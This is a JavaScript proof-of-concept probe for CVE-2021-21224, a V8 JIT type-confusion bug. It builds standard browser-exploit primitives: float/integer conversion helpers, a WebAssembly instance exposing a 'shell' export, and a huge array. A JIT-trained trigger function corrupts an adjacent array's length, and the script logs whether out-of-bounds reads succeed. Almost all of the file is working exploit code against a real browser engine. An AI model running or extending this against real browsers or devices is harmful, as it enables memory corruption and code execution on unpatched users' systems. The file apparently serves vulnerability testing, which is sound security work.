// CVE-2021-21224 trigger probe. Everything built asynchronously: the device aborts a
// launch if the page blocks too long, and the setup alone allocates ~64M doubles.
var print = (typeof print === 'function') ? print : console.log;
if (typeof console === 'undefined') { var console = { log: function(){} }; }
window.onerror = function (m) { print('p21224 ERR ' + m); return false; };
print('p21224 loaded');
var buf = new ArrayBuffer(8);
var f64_buf = new Float64Array(buf);
var u64_buf = new Uint32Array(buf);

var arraybuf = new ArrayBuffer(0x13373);
var wasm_code = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0, 1, 4, 1, 96, 0, 0, 3, 2, 1, 0, 7, 9, 1, 5, 115, 104, 101, 108, 108, 0, 0, 10, 4, 1, 2, 0, 11]);
var mod = new WebAssembly.Module(wasm_code);
var wasm_instance = new WebAssembly.Instance(mod);
var shell = wasm_instance.exports.shell;
var obj_array = [1337331,1337332,1337333,1337334,wasm_instance,wasm_instance,1337336,1337337];


function ftoi(val) {
         f64_buf[0] = val;
         return BigInt(u64_buf[0]) + (BigInt(u64_buf[1]) << 32n);
}
function itof(val) {
         u64_buf[0] = Number(val & 0xffffffffn);
         u64_buf[1] = Number(val >> 32n);
         return f64_buf[0];
}

array = Array(0x40000).fill(1.1);
args = Array(0x100 - 1).fill(array);
args.push(Array(0x40000 - 4).fill(2.2));
giant_array = Array.prototype.concat.apply([], args);
giant_array.splice(giant_array.length, 0, 3.3, 3.3, 3.3);

length_as_double =
    new Float64Array(new BigUint64Array([0x2424242400000001n]).buffer)[0];

function trigger(array) {
  var x = array.length;
  x -= 67108861;
  x = Math.max(x, 0);
  x *= 6;
  x -= 5;
  x = Math.max(x, 0);

  let corrupting_array = [0.1, 0.1];
  let corrupted_array = [0.1];

  corrupting_array[x] = length_as_double;
  return [corrupting_array, corrupted_array];
}



corrupted_array = trigger(giant_array)[1];

var search_space = [[(0x8040000-8)/8, 0x805b000/8], [(0x805b000)/8, (0x83c1000/8)-1], [0x8400000/8, (0x8701000/8)-1], [0x8740000/8, (0x8ac1000/8)-1], [0x8b00000/8, (0x9101000/8)-1]];

var total = 0, built = false;
function build() {
  try { giant_array = Array.prototype.concat.apply([], args); giant_array.splice(giant_array.length, 0, 3.3, 3.3, 3.3); }
  catch (e) { print('p21224 build-threw ' + e.name); return; }
  built = true; print('p21224 built len=' + giant_array.length); setTimeout(chunk, 200);
}
function chunk() {
  var end = total + 2000;
  try { for (; total < end && total < 30000; ++total) trigger(giant_array); } catch (e) { print('p21224 loop-threw ' + e.name); }
  if (total < 30000) { if (total % 8000 === 0) print('p21224 progress ' + total); setTimeout(chunk, 0); return; }
  var pair; try { pair = trigger(giant_array); } catch (e) { print('p21224 final-threw ' + e.name); return; }
  var len = pair[0].length, oob = "no";
  try { var v = pair[0][0x100000 / 8 + 9]; if (typeof v === 'number') oob = "yes"; } catch (e) { oob = "throw:" + e.name; }
  print('p21224 corrupt_len=' + len + ' oob=' + oob);
  print('p21224 RESULT ' + (len !== 2 ? 'LEN-CORRUPT' : 'no-corrupt'));
}
setTimeout(build, 1500);
